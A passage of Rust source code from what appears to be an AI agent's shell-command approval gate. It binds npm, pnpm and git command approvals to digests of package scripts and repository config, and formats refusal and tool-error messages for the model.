        file_line(&mut text, worktree, name);
    }
    for field in manager.fields {
        match package.whole.get(*field) {
            Some(value) => {
                let _ = writeln!(text, "{field}={value}");
            }
            None => {
                let _ = writeln!(text, "{field}");
            }
        }
    }
    text
}

/// One line per script of `names` in `scripts`, `name=text`, or `name` alone
/// where it is absent -- so a script that appears later is a change.
fn script_lines<'a>(
    text: &mut String,
    scripts: &serde_json::Map<String, serde_json::Value>,
    names: impl IntoIterator<Item = &'a str>,
) {
    for name in names {
        match scripts.get(name).and_then(serde_json::Value::as_str) {
            Some(script) => {
                let _ = writeln!(text, "{name}={script}");
            }
            None => {
                let _ = writeln!(text, "{name}");
            }
        }
    }
}

/// The sha256 of the scripts `names` `manager` runs in the worktree's
/// `package.json`, each with the `pre` and `post` scripts it runs around it,
/// after [`manager_files`], for `start` after [`NPM_DEFAULT_START`]'s file,
/// and, for a manager that may install first, followed by its lifecycle
/// scripts. `None` when the `package.json` cannot be read.
fn manager_scripts_digest(manager: &Manager, worktree: &Path, names: &[&str]) -> Option<String> {
    let package = manager_package(manager, worktree)?;
    let mut text = manager_files(manager, worktree, &package);
    let (start, server) = NPM_DEFAULT_START;
    if names.contains(&start) {
        file_line(&mut text, worktree, server);
    }
    for name in names {
        let each = [
            format!("pre{name}"),
            (*name).to_owned(),
            format!("post{name}"),
        ];
        script_lines(&mut text, &package.scripts, each.iter().map(String::as_str));
    }
    if manager.installs_before_run {
        script_lines(
            &mut text,
            &package.scripts,
            manager.lifecycle.iter().copied(),
        );
    }
    Some(sha256_hex(text.as_bytes()))
}

/// The sha256 an install of `manager` binds to: [`manager_files`], then the
/// workspace's own lifecycle scripts, one per line in its order. Dependencies'
/// scripts are not in it: the receipt says they are [`LIFECYCLE_SCRIPTS`].
/// `None` when the `package.json` cannot be read.
fn manager_lifecycle_digest(manager: &Manager, worktree: &Path) -> Option<String> {
    let package = manager_package(manager, worktree)?;
    let mut text = manager_files(manager, worktree, &package);
    script_lines(
        &mut text,
        &package.scripts,
        manager.lifecycle.iter().copied(),
    );
    Some(sha256_hex(text.as_bytes()))
}

/// The sha256 of the npm scripts `names`: [`manager_scripts_digest`] for npm.
#[must_use]
pub fn scripts_digest(worktree: &Path, names: &[&str]) -> Option<String> {
    manager_scripts_digest(&NPM, worktree, names)
}

/// The sha256 an `npm run <name>` approval binds to ([`scripts_digest`] of
/// that one script).
#[must_use]
pub fn script_digest(worktree: &Path, name: &str) -> Option<String> {
    scripts_digest(worktree, &[name])
}

/// The sha256 an `npm install` approval binds to: [`npm_files`], then the
/// workspace's own lifecycle scripts, each `name=text` or `name` alone where
/// absent, one per line in [`LIFECYCLE`]'s order.
#[must_use]
pub fn lifecycle_digest(worktree: &Path) -> Option<String> {
    manager_lifecycle_digest(&NPM, worktree)
}

/// Whether `word` is a plain package name, as `npm install <name>` may
/// carry under a standing approval: a name, a scope, a version -- no path,
/// no URL, no protocol, no option.
fn plain_package(word: &str) -> bool {
    !word.is_empty()
        // An option word is refused before this, once, for every form.
        && !word.starts_with(['.', '/', '~'])
        && !word.contains("..")
        && word.chars().all(|c| {
            c.is_ascii_lowercase()
                || c.is_ascii_digit()
                || ['-', '.', '_', '/', '@', '^', '~', '*'].contains(&c)
        })
}

/// A line's direct package-manager commands: each script-running one's
/// manager and scripts, in order, and each install's manager.
type ManagerCommands = (Vec<(&'static Manager, Vec<String>)>, Vec<&'static Manager>);

/// What a line's direct `npm` and `pnpm` commands run, when every one of
/// them is a form a standing approval covers (review round 2, finding 2):
/// `run <name>`, `test|start|stop|restart`, and the manager's
/// [`Manager::installs`] -- the program exactly, never a path to one (review
/// round 3, finding 6), with no option word anywhere and no environment
/// prefix, which can choose what npm runs as `.npmrc` does (finding 4).
/// The scripts of each script-running one, in order, and each install.
/// `None` for any other such command on the line; the caller also compares
/// the counts with the gate's segments, so one inside a wrapper is never
/// standing.
fn npm_commands(command: &str) -> Option<ManagerCommands> {
    let list = shell::parse(command).ok()?;
    let mut scripts = Vec::new();
    let mut installs = Vec::new();
    for simple in list.simple_commands() {
        let Some((manager, words)) = manager_words(&simple.words) else {
            continue;
        };
        if !simple.assignments.is_empty() {
            return None;
        }
        if words.iter().any(|w| !w.literal || w.text.starts_with('-')) {
            return None;
        }
        let rest: Vec<&str> = words[1..].iter().map(|w| w.text.as_str()).collect();
        let installs_as = |sub: &str, packages: &[&str]| {
            manager.installs.iter().any(|(name, carries)| {
                *name == sub
                    && (packages.is_empty()
                        || (*carries == Carries::PlainPackages
                            && packages.iter().all(|p| plain_package(p))))
            })
        };
        match rest.as_slice() {
            [run, name] if *run == NPM_RUN => scripts.push((manager, vec![(*name).to_owned()])),
            [sub] if NPM_NAMED.iter().any(|(name, _)| name == sub) => {
                let names = NPM_NAMED
                    .iter()
                    .find(|(name, _)| name == sub)
                    .map_or(&[][..], |(_, names)| *names);
                scripts.push((
                    manager,
                    names.iter().map(|name| (*name).to_owned()).collect(),
                ));
            }
            [sub, packages @ ..] if installs_as(sub, packages) => installs.push(manager),
            _ => return None,
        }
    }
    Some((scripts, installs))
}

/// The digests a line's package-manager segments bind to: per script for a
/// script-running one, per install the lifecycle digest of its manager.
#[derive(Debug, Clone, Default)]
struct Digests {
    /// The digest of each direct script-running command, or `None` when the
    /// line's script-running segments cannot all be named, and none can be
    /// covered.
    runs: Option<Vec<String>>,
    /// The lifecycle digest of each install, or `None` when the line's
    /// installs cannot all be read as the worktree's own.
    lifecycle: Option<Vec<String>>,
}

impl Digests {
    /// `npm_env` is whether the session passes an `npm_config_*` or
    /// `pnpm_config_*` variable, which changes what npm or pnpm runs as
    /// `.npmrc` does: then no such command is standing.
    fn of(command: &str, segments: &[Segment], worktree: &Path, npm_env: bool) -> Self {
        let count = |kind: Bound| {
            segments
                .iter()
                .filter(|s| s.shape.as_ref().and_then(bound) == Some(kind))
                .count()
        };
        let read = npm_commands(command).filter(|_| !npm_env);
        let runs = read
            .as_ref()
            .filter(|(names, _)| names.len() == count(Bound::Script))
            .and_then(|(names, _)| {
                names
                    .iter()
                    .map(|(manager, each)| {
                        let each: Vec<&str> = each.iter().map(String::as_str).collect();
                        manager_scripts_digest(manager, worktree, &each)
                    })
                    .collect()
            });
        let lifecycle = read
            .as_ref()
            .filter(|(_, installs)| installs.len() == count(Bound::Lifecycle))
            .and_then(|(_, installs)| {
                installs
                    .iter()
                    .map(|manager| manager_lifecycle_digest(manager, worktree))
                    .collect()
            });
        Self { runs, lifecycle }
    }

    /// The digests an entry for `shape` must hold to cover it: one per
    /// script for a script-running `npm` or `pnpm`, one per install for an
    /// install, none for any program that is no package manager. `None` when
    /// they cannot be named, and for every other package-manager command: no
    /// standing approval covers it.
    fn wanted(&self, shape: &Shape) -> Option<Vec<Option<String>>> {
        let all = |digests: &Option<Vec<String>>| {
            digests
                .as_ref()
                .map(|digests| digests.iter().cloned().map(Some).collect())
        };
        match bound(shape) {
            None if manages(&shape.program) => None,
            None => Some(vec![None]),
            Some(Bound::Lifecycle) => all(&self.lifecycle),
            Some(Bound::Script) => all(&self.runs),
        }
    }
}

/// The prefixes of the environment variables npm and pnpm read as config:
/// `npm_config_*`, and pnpm 11.21.0's `pnpm_config_*` (its config reader's
/// `env.js`). Case-insensitive.
const CONFIG_PREFIXES: &[&str] = &["npm_config_", "pnpm_config_"];

/// The config variables a session may pass and keep npm and pnpm standing:
/// npm's cache directory, which stores tarballs, and pnpm's store
/// directory, which stores packages; neither chooses anything that runs.
/// T1's regimen passes them by ruling (#301, 5981651636: the default five
/// plus `npm_config_cache`; #484: plus `pnpm_config_store_dir`, which pnpm
/// 11.21.0 reads, lower- or upper-case, where it ignores
/// `npm_config_store_dir`). Exactly these spellings; every other config
/// variable makes npm and pnpm non-standing.
pub const NPM_CONFIG_EXCUSED: &[&str] = &[
    "npm_config_cache",
    "NPM_CONFIG_CACHE",
    "pnpm_config_store_dir",
    "PNPM_CONFIG_STORE_DIR",
];

/// The free reads that print commits, whose output a `gpg.*`, `format.pretty`
/// or `pretty.*` key can make run `gpg.program`.
const GIT_PRINTS_COMMITS: &[&str] = &["log", "show"];

/// The config key `git branch` sorts by, as `git config --name-only`
/// prints it.
const GIT_BRANCH_SORT: &str = "branch.sort";

/// The `git branch` options that print each branch's commit.
const GIT_BRANCH_VERBOSE: &[&str] = &["-v", "-vv", "--verbose"];

/// What a free read depends on in the repository, beyond its own argv.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Repository {
    /// Its `info/attributes` holds something: an attribute there can name a
    /// filter or a diff driver, which no override reaches.
    pub info_attributes: bool,
    /// Its effective config has a `gpg.*`, `format.pretty` or `pretty.*`
    /// key.
    pub signing: bool,
    /// Its effective config has a `branch.sort`, which `git branch` sorts
    /// by -- a `signature` key runs `gpg.program` -- and which a `-c`
    /// override does not replace: the key is multi-valued (review round 3,
    /// finding 2; measured on git 2.50.1).
    pub branch_sort: bool,
}

/// Reads [`Repository`] for a worktree, or nothing when it cannot be read.
pub type RepositoryReader = fn(&Path) -> Option<Repository>;

/// git, read-only, in `worktree` with nothing but `PATH` and `HOME` and
/// the free read's own overrides.
pub(crate) fn git_reading(worktree: &Path, args: &[&str]) -> Option<std::process::Output> {
    let mut command = Command::new("git");
    command.env_clear();
    for key in ["PATH", "HOME"] {
        if let Some(value) = std::env::var_os(key) {
            command.env(key, value);
        }
    }
    command
        .args(GIT_FREE_CONFIG)
        .args(args)
        .current_dir(worktree)
        .stdin(Stdio::null())
        .output()
        .ok()
}

/// git's own reading of what a free read depends on in `worktree`:
/// `rev-parse --git-path info/attributes`, and `config --includes
/// --name-only --get-regexp` for the signing, format and branch-sort keys,
/// includes followed. `None` when either cannot be read.
#[must_use]
pub fn git_repository(worktree: &Path) -> Option<Repository> {
    let path = git_reading(worktree, &["rev-parse", "--git-path", "info/attributes"])?;
    if !path.status.success() {
        return None;
    }
    let path = String::from_utf8(path.stdout).ok()?;
    let path = worktree.join(path.trim_end_matches('\n'));
    let info_attributes = std::fs::read_to_string(&path)
        .map(|text| !text.trim().is_empty())
        .or_else(|why| {
            if why.kind() == std::io::ErrorKind::NotFound {
                Ok(false)
            } else {
                Err(why)
            }
        })
        .ok()?;
    let keys = git_reading(
        worktree,
        &[
            "config",
            "--includes",
            "--name-only",
            "--get-regexp",
            r"^(gpg|pretty)\.|^format\.pretty$|^branch\.sort$",
        ],
    )?;
    // Exit 1 is "no such key"; anything else but 0 is unread.
    let keys = match keys.status.code() {
        Some(0) => String::from_utf8_lossy(&keys.stdout).into_owned(),
        Some(1) => String::new(),
        _ => return None,
    };
    let signing = keys
        .lines()
        .any(|key| key != "format.pretty" && key != GIT_BRANCH_SORT);
    let branch_sort = keys.lines().any(|key| key == GIT_BRANCH_SORT);
    Some(Repository {
        info_attributes,
        signing,
        branch_sort,
    })
}

/// Reads one git alias, read-only, from the repository's and the user's
/// config: `git config --get alias.<name>` in the worktree.
pub type AliasReader = fn(&Path, &str) -> Option<String>;

/// git's own reading of `alias.<name>` in `worktree`, with nothing but
/// `PATH` and `HOME` passed: no repository hook runs for `git config`.
#[must_use]
pub fn git_alias(worktree: &Path, name: &str) -> Option<String> {
    let mut command = Command::new("git");
    command.env_clear();
    for key in ["PATH", "HOME"] {
        if let Some(value) = std::env::var_os(key) {
            command.env(key, value);
        }
    }
    let output = command
        .args(GIT_FREE_CONFIG)
        .args(["config", "--get", &format!("alias.{name}")])
        .current_dir(worktree)
        .stdin(Stdio::null())
        .output()
        .ok()?;
    if !output.status.success() {
        return None;
    }
    let text = String::from_utf8(output.stdout).ok()?;
    Some(text.trim_end_matches('\n').to_owned())
}

/// A `bash` call's command, judged: what the gate said once aliases are
/// expanded and approvals applied, and what runs if it runs.
#[derive(Debug, Clone)]
pub struct Judged {
    /// The command line, as the model sent it.
    pub command: String,
    /// The argv its line records: `bash -c <command>`.
    pub argv: Vec<String>,
    /// What runs: `argv`, or a free git read rewritten with its overrides.
    pub run: Vec<String>,
    /// Every segment's verdict.
    pub judgement: Judgement,
    /// Whether the line is a git alias, which no standing approval covers.
    pub alias: bool,
    /// For each segment, the allow-set entry that approved it.
    pub covered_by: Vec<Option<usize>>,
    digests: Digests,
}

impl Judged {
    /// What the line comes to.
    #[must_use]
    pub fn outcome(&self) -> shell_gate::Outcome {
        self.judgement.outcome()
    }

    /// The first prompting segment's `why`, as the log words it.
    #[must_use]
    pub fn why(&self) -> Option<&'static str> {
        self.judgement
            .segments
            .iter()
            .find_map(|segment| match &segment.verdict {
                Verdict::Prompt(why) => Some(why_word(why)),
                _ => None,
            })
    }

    /// Whether a standing decision can answer the prompt: every prompting
    /// segment has a shape, the line is no alias, and an `npm run` script
    /// can be named.
    #[must_use]
    pub fn standing(&self) -> bool {
        !self.alias
            && self.judgement.segments.iter().all(|segment| {
                !matches!(segment.verdict, Verdict::Prompt(_))
                    || segment
                        .shape
                        .as_ref()
                        .is_some_and(|shape| self.digests.wanted(shape).is_some())
            })
    }

    /// The entries a standing decision of `scope` grants: one per prompting
    /// segment's shape, and per digest it binds to.
    #[must_use]
    pub fn grants(&self, scope: Scope, decided_at: u64) -> Vec<Entry> {
        let why = self.why().map(str::to_owned);
        let mut out: Vec<Entry> = Vec::new();
        for segment in &self.judgement.segments {
            if !matches!(segment.verdict, Verdict::Prompt(_)) {
                continue;
            }
            let Some(shape) = &segment.shape else {
                continue;
            };
            for digest in self.digests.wanted(shape).unwrap_or_default() {
                let entry = Entry {
                    shape: shape.clone(),
                    digest,
                    scope,
                    origin: Origin::Operator,
                    decided_at: Some(decided_at),
                    why: why.clone(),
                    approved_unix_ms: None,
                };
                if !out
                    .iter()
                    .any(|e| e.shape == entry.shape && e.digest == entry.digest)
                {
                    out.push(entry);
                }
            }
        }
        out
    }

    /// Every prompting segment approved `once`, by a decision on this line.
    pub fn approve_once(&mut self) {
        let line = self.command.clone();
        let once = Approval::Once { line: line.clone() };
        for segment in &mut self.judgement.segments {
            if matches!(segment.verdict, Verdict::Prompt(_)) && once.covers(&line, segment) {
                segment.verdict = Verdict::Approved(Scope::Once);
            }
        }
    }
}

/// The gate as the loop holds it: the denylist, the worktree an `npm`
/// digest and a git alias are read in, and how an alias is read.
#[derive(Debug, Clone)]
pub struct Gate {
    /// The list the drive judges by: [`Denylist::standard`].
    pub denylist: Denylist,
    /// The worktree, absolute.
    pub worktree: PathBuf,
    /// How a git alias is read.
    pub aliases: AliasReader,
    /// How the repository's state that a free read depends on is read.
    pub repository: RepositoryReader,
    /// Whether the session passes an `npm_config_*` variable: then no `npm`
    /// command is standing.
    pub npm_env: bool,
}

impl Gate {
    /// The drive's gate over `worktree`, for a session passing
    /// `environment` (the policy's names).
    #[must_use]
    pub fn standard(worktree: &Path) -> Self {
        Self {
            denylist: Denylist::standard(),
            worktree: worktree.to_path_buf(),
            aliases: git_alias,
            repository: git_repository,
            npm_env: false,
        }
    }

    /// The same, knowing the environment a command is passed: an
    /// `npm_config_*` name makes every `npm` command non-standing, since it
    /// changes what npm runs as `.npmrc` does -- except
    /// [`NPM_CONFIG_EXCUSED`].
    #[must_use]
    pub fn passing(mut self, environment: &[String]) -> Self {
        self.npm_env = environment.iter().any(|name| {
            let lower = name.to_ascii_lowercase();
            CONFIG_PREFIXES
                .iter()
                .any(|prefix| lower.starts_with(prefix))
                && !NPM_CONFIG_EXCUSED.contains(&name.as_str())
        });
        self
    }

    /// Whether the free read `words` (`git <sub> …`) can run as one in this
    /// repository: its `info/attributes` is empty or absent, and, for a read
    /// that prints commits -- `log`, `show`, and `git branch` verbose, with a
    /// format, or under a configured `branch.sort` -- no `gpg.*`,
    /// `format.pretty` or `pretty.*` key is in its effective config.
    /// Unreadable is not free.
    fn still_free(&self, words: &[String]) -> bool {
        let Some(repository) = (self.repository)(&self.worktree) else {
            return false;
        };
        let sub = words.get(1).map_or("", String::as_str);
        let prints_commits = GIT_PRINTS_COMMITS.contains(&sub)
            || (sub == "branch"
                && (repository.branch_sort
                    || words[2..].iter().any(|w| {
                        GIT_BRANCH_VERBOSE.contains(&w.as_str()) || w.starts_with("--format")
                    })));
        let blocked = repository.info_attributes || (prints_commits && repository.signing);
        !blocked
    }

    /// Judge `command` against `allowed`: the gate's verdict on the argv
    /// it would run, a git alias read through to its expansion, a free read
    /// kept free only where it can run with its overrides, and each
    /// prompting segment approved where an entry covers it.
    #[must_use]
    pub fn judge(&self, command: &str, allowed: &[Entry]) -> Judged {
        let argv = argv_of(command);
        let mut judgement = shell_gate::judge_argv(&argv, &self.denylist);
        let mut alias = false;
        let mut run = argv.clone();
        let simple = simple_git(command);
        let mut free_words = simple.clone();
        if let Some(words) = &simple
            && let [only] = judgement.segments.as_slice()
            && matches!(only.verdict, Verdict::Prompt(Why::Dynamic(_)))
            && let Some(expanded) = (self.aliases)(&self.worktree, &words[1])
        {
            alias = true;
            if let Some(shell_text) = expanded.strip_prefix('!') {
                // A shell alias is dynamic, so it prompts -- but what it runs
                // still meets the denylist, judged by its true shape.
                let inner = shell_gate::judge_argv(&argv_of(shell_text), &self.denylist);
                if inner.refused_by().is_some() {
                    judgement = inner;
                }
                free_words = None;
            } else if let Some(expansion) = alias_words(&expanded) {
                let mut words_now = vec!["git".to_owned()];
                words_now.extend(expansion);
                words_now.extend(words[2..].iter().cloned());
                judgement = shell_gate::judge_argv(&words_now, &self.denylist);
                free_words = Some(words_now);
            } else {
                free_words = None;
            }
        }
        let rewritable = free_words.as_ref().filter(
            |_| matches!(judgement.segments.as_slice(), [only] if only.verdict == Verdict::Free),
        );
        let rewritable = rewritable.filter(|words| self.still_free(words));
        if let Some(words) = rewritable {
            run = free_read(words);
        } else {
            // A free read this cannot run with its overrides is not free.
            for segment in &mut judgement.segments {
                if segment.verdict == Verdict::Free && segment.shape.is_some() {
                    segment.verdict = Verdict::Prompt(Why::NotApproved);
                }
            }
        }
        let digests = Digests::of(command, &judgement.segments, &self.worktree, self.npm_env);
        let mut judged = Judged {
            command: command.to_owned(),
            argv,
            run,
            covered_by: vec![None; judgement.segments.len()],
            judgement,
            alias,
            digests,
        };
        if !alias {
            cover(&mut judged, allowed);
        }
        judged
    }
}

/// Each prompting segment of `judged` an entry of `allowed` covers, approved
/// under that entry's scope: its shape by the gate's own `covers`, and its
/// digests, where it binds any, every one held by an entry of that shape.
fn cover(judged: &mut Judged, allowed: &[Entry]) {
    let line = judged.command.clone();
    for (at, segment) in judged.judgement.segments.iter_mut().enumerate() {
        if !matches!(segment.verdict, Verdict::Prompt(_)) {
            continue;
        }
        let Some(shape) = segment.shape.clone() else {
            continue;
        };
        let Some(wanted) = judged.digests.wanted(&shape) else {
            continue;
        };
        let covering = |entry: &Entry| {
            Approval::Standing {
                scope: entry.scope,
                shape: entry.shape.clone(),
            }
            .covers(&line, segment)
        };
        let all_held = wanted.iter().all(|digest| {
            allowed
                .iter()
                .any(|entry| covering(entry) && entry.digest == *digest)
        });
        if !all_held {
            continue;
        }
        let Some(first) = allowed
            .iter()
            .position(|entry| covering(entry) && wanted.contains(&entry.digest))
        else {
            continue;
        };
        segment.verdict = Verdict::Approved(allowed[first].scope);
        judged.covered_by[at] = Some(first);
    }
}

/// The words of `command` when it is one plain git call -- one simple
/// command, no assignment or redirection, every word literal, `git` then a
/// subcommand with no option before it -- which a free read can be run as
/// directly, and an alias read through.
fn simple_git(command: &str) -> Option<Vec<String>> {
    let list = shell::parse(command).ok()?;
    let [and_or] = list.items.as_slice() else {
        return None;
    };
    let [link] = and_or.chain.as_slice() else {
        return None;
    };
    let [shell::Command::Simple(simple)] = link.pipeline.as_slice() else {
        return None;
    };
    if and_or.background
        || !simple.assignments.is_empty()
        || !simple.redirections.is_empty()
        || simple.words.iter().any(|w| !w.literal)
    {
        return None;
    }
    let words: Vec<String> = simple.words.iter().map(|w| w.text.clone()).collect();
    (words.first().map(String::as_str) == Some("git")
        && words.get(1).is_some_and(|sub| !sub.starts_with('-')))
    .then_some(words)
}

/// An alias's value as words, when it is literal words alone.
fn alias_words(value: &str) -> Option<Vec<String>> {
    let list = shell::parse(value).ok()?;
    let [and_or] = list.items.as_slice() else {
        return None;
    };
    let [link] = and_or.chain.as_slice() else {
        return None;
    };
    let [shell::Command::Simple(simple)] = link.pipeline.as_slice() else {
        return None;
    };
    if !simple.assignments.is_empty()
        || !simple.redirections.is_empty()
        || simple.words.is_empty()
        || simple.words.iter().any(|w| !w.literal)
    {
        return None;
    }
    Some(simple.words.iter().map(|w| w.text.clone()).collect())
}

/// A free git read as it runs: `git`, git's programs off, the subcommand,
/// the diff programs and submodules off where it takes them, then the
/// model's arguments.
fn free_read(words: &[String]) -> Vec<String> {
    let mut run = vec!["env".to_owned()];
    run.extend(GIT_FREE_ENV.iter().map(|w| (*w).to_owned()));
    run.push("git".to_owned());
    run.extend(GIT_FREE_CONFIG.iter().map(|w| (*w).to_owned()));
    run.push(words[1].clone());
    if GIT_DIFFING.contains(&words[1].as_str()) {
        run.extend(GIT_NO_PROGRAMS.iter().map(|w| (*w).to_owned()));
    }
    if GIT_SUBMODULE_READS.contains(&words[1].as_str()) {
        run.push(GIT_NO_SUBMODULES.to_owned());
    }
    run.extend(words[2..].iter().cloned());
    run
}

/// What a refused call shows the model, in the ordinary register: `detail` is
/// the denylist's entry, or the call's arguments.
#[must_use]
pub fn refusal_text(reason: log::ToolRefusal, detail: &str) -> String {
    match reason {
        log::ToolRefusal::Denylist => format!(
            "(the drive did not run this command: `{detail}` is on the drive's denylist, which \
             no approval grants.)\n"
        ),
        log::ToolRefusal::Declined => {
            "(the drive did not run this command: the user declined it.)\n".to_owned()
        }
        // With the parser's own error: the model finds its call in the
        // conversation as what could be read of it, which looks right.
        log::ToolRefusal::Unparsable => {
            let read = serde_json::from_str::<serde_json::Value>(detail);
            let why = read
                .err()
                .map_or_else(String::new, |why| format!(": {why}"));
            format!(
                "(the drive did not run this call: its arguments are not the JSON object \
                 {{\"command\": \"...\"}} the `{BASH}` tool takes{why}.)\n"
            )
        }
        _ => format!("(the drive did not run this call: {}.)\n", reason.tag()),
    }
}

/// What each call of an answer that the output cap ended is told (#1205), in a
/// session that declares `tools`. None of them ran, as in Pi and `OpenCode` 2
/// (`pi:packages/agent/src/agent-loop.ts:478`,
/// `oc:packages/ai/src/protocols/openai-chat.ts:1196`). The same long file would
/// be cut off again, so the model is told how to write one in parts, as Qwen
/// Code tells it (`qc:packages/core/src/core/coreToolScheduler.ts:490`).
///
/// It is short enough to stay as it is in a step that a rebuild collapses
/// ([`crate::meditation::render::collapsed`]).
#[must_use]
pub fn cut_off_text(tools: &[ToolDefinition]) -> String {
    let declared = |name: &str| tools.iter().any(|tool| tool.name == name);
    let in_parts = if declared(super::standard::WRITE) && declared(super::standard::EDIT) {
        "first `write` only its first part, then add the rest with `edit`"
    } else {
        "first write only its first part, then add the rest"
    };
    format!(
        "This call did not run. Your answer reached the output limit and was cut off, and none of \
         its calls ran, whole or not. Nothing was changed. Make your calls again with less in \
         each answer, since smaller parts will fit. For a long file, {in_parts}, one part in \
         each answer."
    )
}

/// What a call of `name` is told, a tool that the session does not have beside
/// its own `tools`. Pi, `OpenCode` 2 and Qwen Code each answer such a call, and
/// the model goes on (`pi:packages/agent/src/agent-loop.ts:720`,
/// `oc:packages/core/src/session/runner/publish-llm-event.ts:569`). Their words
/// differ, so Qwen Code's, with the three names that are nearest to it
/// (`qc:packages/core/src/core/coreToolScheduler.ts:2778,2846-2880`).
#[must_use]
pub fn no_such_tool_text(name: &str, tools: &[ToolDefinition]) -> String {
    let mut names: Vec<&str> = tools.iter().map(|tool| tool.name.as_str()).collect();
    names.sort_by_key(|near| (!name.starts_with(near), letters_between(name, near)));
    let near: Vec<String> = names
        .iter()
        .take(3)
        .map(|near| format!("\"{near}\""))
        .collect();
    let one_of = if near.len() > 1 { "one of: " } else { "" };
    format!(
        "Tool \"{name}\" not found in registry. Tools must use the exact names that are \
         registered. Did you mean {one_of}{}?",
        near.join(", ")
    )
}

/// How many letters are to be put in, taken out or changed to make `one` out
/// of `other`: Levenshtein's distance.
fn letters_between(one: &str, other: &str) -> usize {
    let other: Vec<char> = other.chars().collect();
    let mut row: Vec<usize> = (0..=other.len()).collect();
    for (at, letter) in one.chars().enumerate() {
        let mut corner = std::mem::replace(&mut row[0], at + 1);
        for (to, theirs) in other.iter().enumerate() {
            let changed = corner + usize::from(letter != *theirs);
            corner = row[to + 1];
            row[to + 1] = changed.min(row[to] + 1).min(corner + 1);
        }
    }
    row[other.len()]
}

/// The working directory a call's line records: `worktree` as a `~` path
/// when it lies under `home`, never expanded to a user; else as given.
#[must_use]
pub fn cwd_label(worktree: &Path, home: Option<&Path>) -> String {
    if let Some(home) = home.filter(|home| !home.as_os_str().is_empty())
        && let Ok(rest) = worktree.strip_prefix(home)
    {
        let rest = rest.to_string_lossy();
        return if rest.is_empty() {
            "~".to_owned()
        } else {
            format!("~/{rest}")
        };
    }
    worktree.to_string_lossy().into_owned()
}

/// What a regimen declares for the loop.
// Each flag is one of the regimen's own on-or-off switches, as it wrote it.
#[allow(clippy::struct_excessive_bools)]
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Declared {
    /// The pre-seeded session allow set, as written.
    pub allowed_commands: Vec<String>,
    /// `[limits] max_steps`.
    pub max_steps: Option<u32>,
    /// The stance, as written.
    pub approval_policy: Option<String>,
    /// `approval = "none"`: no gate decision, no prompt.
    pub approvals_off: bool,
    /// `tool_call_text_fallback = "on"`: a call written as text is
    /// recovered when a turn makes no native call (#560).
    pub text_fallback: bool,
    /// `[tool_output]`: the cap on what the model is shown of a tool's
    /// output (#554), the convention's default when the table is absent.
    pub output_cap: OutputCap,
    /// `tool_surface`: the tools the model is offered (#557).
    pub surface: ToolSurface,
    /// Whether background commands are on (#614): always, in a served
    /// session.
    pub background: bool,
    /// The default timeout of a call, in milliseconds (#613); `None`,
    /// none.
    pub timeout_ms: Option<u64>,
}

/// The tool surface lever (#557): the tools the model is offered.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum ToolSurface {
    /// `bash` alone: today's, the default.
    #[default]
    Bash,
    /// `bash`, then the standard set: `read`, `write`, `edit`.
    Standard,
}

impl ToolSurface {
    /// The tools a request declares under this surface, with background
    /// commands (#614) when `background`: `bash` with `is_background`, and
    /// `task_stop` last.
    #[must_use]
    pub fn tools_with(self, background: bool) -> Vec<ToolDefinition> {
        let mut tools = vec![bash_tool_with(background)];
        if self == Self::Standard {
            tools.extend(super::standard::definitions());
        }
        if background {
            tools.push(super::background::task_stop_tool());
        }
        tools
    }

    /// [`Self::tools_with`], once calls time out (#613): `bash` with
    /// `timeout`, its description naming `timeout`'s default.
    #[must_use]
    pub fn tools_timed(self, background: bool, timeout: Option<u64>) -> Vec<ToolDefinition> {
        let mut tools = self.tools_with(background);
        tools[0] = bash_tool_timed(background, timeout);
        tools
    }

    /// The tools a request declares under this surface, in order.
    #[must_use]
    pub fn tools(self) -> Vec<ToolDefinition> {
        let mut tools = vec![bash_tool()];
        if self == Self::Standard {
            tools.extend(super::standard::definitions());
        }
        tools
    }

    /// The read tool the surface offers, by name, when it offers one.
    #[must_use]
    pub fn read_tool(self) -> Option<String> {
        (self == Self::Standard).then(|| super::standard::READ.to_owned())
    }
}

/// `tool_surface` read: `bash` (the default) or `standard`.
///
/// # Errors
///
/// Any other value.
pub fn tool_surface(regimen: &Regimen) -> Result<ToolSurface, String> {
    match regimen.get(TOOL_SURFACE) {
        None => Ok(ToolSurface::Bash),
        Some(regimen::Value::String(word)) if word == "bash" => Ok(ToolSurface::Bash),
        Some(regimen::Value::String(word)) if word == "standard" => Ok(ToolSurface::Standard),
        Some(_) => Err(format!(
            "`{TOOL_SURFACE}` takes \"bash\" (the default) or \"standard\""
        )),
    }
}

/// `[tool_output]` read: the default cap when absent; `cap = false` turns it
/// off (the output kept whole); `max_lines` and `max_bytes` set the limits.
///
/// # Errors
///
/// A table of the wrong shape: `cap` not a boolean, or a limit not a
/// positive integer.
pub fn output_cap(regimen: &Regimen) -> Result<OutputCap, String> {
    let Some(value) = regimen.get(TOOL_OUTPUT) else {
        return Ok(OutputCap::DEFAULT);
    };
    let regimen::Value::Table(table) = value else {
        return Err(format!("`{TOOL_OUTPUT}` is not a table"));
    };
    match table.get("cap") {
        None | Some(regimen::Value::Boolean(true)) => {}
        Some(regimen::Value::Boolean(false)) => return Ok(OutputCap::Keep),
        Some(_) => return Err(format!("`[{TOOL_OUTPUT}] cap` is not a boolean")),
    }
    let OutputCap::Capped {
        max_lines: default_lines,
        max_bytes: default_bytes,
    } = OutputCap::DEFAULT
    else {
        unreachable!("the default caps");
    };
    let limit = |key: &str, default: usize| match table.get(key) {
        None => Ok(default),
        Some(regimen::Value::Integer(n)) if *n > 0 => Ok(usize::try_from(*n).unwrap_or(usize::MAX)),
        Some(_) => Err(format!("`[{TOOL_OUTPUT}] {key}` is not a positive integer")),
    };
    Ok(OutputCap::Capped {
        max_lines: limit("max_lines", default_lines)?,
        max_bytes: limit("max_bytes", default_bytes)?,
    })
}

/// What `regimen` declares for the loop, or `None` when it runs no commands
/// (no [`ALLOWED_COMMANDS`]).
///
/// # Errors
///
/// A key of the wrong shape: `allowed_commands` not a list of non-empty
/// strings, `max_steps` not a positive integer, `approval_policy` not a
/// string.
pub fn declared(regimen: &Regimen) -> Result<Option<Declared>, String> {
    let output_cap = output_cap(regimen)?;
    let surface = tool_surface(regimen)?;
    let in_limits = match regimen.get(LIMITS) {
        None => None,
        Some(regimen::Value::Table(limits)) => match limits.get(MAX_STEPS) {
            None => None,
            Some(regimen::Value::Integer(steps)) if *steps > 0 => {
                Some(u32::try_from(*steps).unwrap_or(u32::MAX))
            }
            Some(_) => {
                return Err(format!(
                    "`[{LIMITS}] {MAX_STEPS}` is not a positive integer"
                ));
